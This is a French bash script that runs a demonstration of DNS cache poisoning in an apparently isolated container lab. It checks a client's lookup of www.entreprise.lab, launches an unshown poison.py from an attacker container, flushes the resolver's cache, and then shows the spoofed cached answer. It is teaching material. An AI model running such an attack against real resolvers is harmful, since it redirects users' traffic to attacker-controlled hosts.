#!/bin/bash
# run_attaque.sh — Demo de l'attaque A1 — laboratoire isole
C_ATT="clab-dns-lab-attaquant"; C_RES="clab-dns-lab-resolveur"; C_CLI="clab-dns-lab-client"
RES_IP="10.53.1.53"; CIBLE="www.entreprise.lab"

echo "############  ATTAQUE A1 : usurpation de $CIBLE  ############"
echo; echo ">>> 1. Ce que le CLIENT voit AVANT l'attaque :"
docker exec "$C_RES" unbound-control flush "$CIBLE" >/dev/null 2>&1
docker exec "$C_CLI" nslookup "$CIBLE" "$RES_IP"

echo; echo ">>> 2. L'attaquant se met a l'ecoute (15 s)..."
docker cp attaque/poison.py "$C_ATT":/tmp/poison.py
docker exec -d "$C_ATT" sh -c "timeout 15 python3 -u /tmp/poison.py > /tmp/poison.log 2>&1"
sleep 2

echo; echo ">>> 3. On vide le cache, le CLIENT redemande $CIBLE (l'attaque joue) :"
docker exec "$C_RES" unbound-control flush "$CIBLE" >/dev/null 2>&1
docker exec "$C_CLI" nslookup "$CIBLE" "$RES_IP"

echo; echo ">>> 4. Ce que le CLIENT voit APRES (depuis le cache empoisonne) :"
docker exec "$C_CLI" nslookup "$CIBLE" "$RES_IP"

echo; echo ">>> 5. Journal de l'attaquant :"
docker exec "$C_ATT" cat /tmp/poison.log
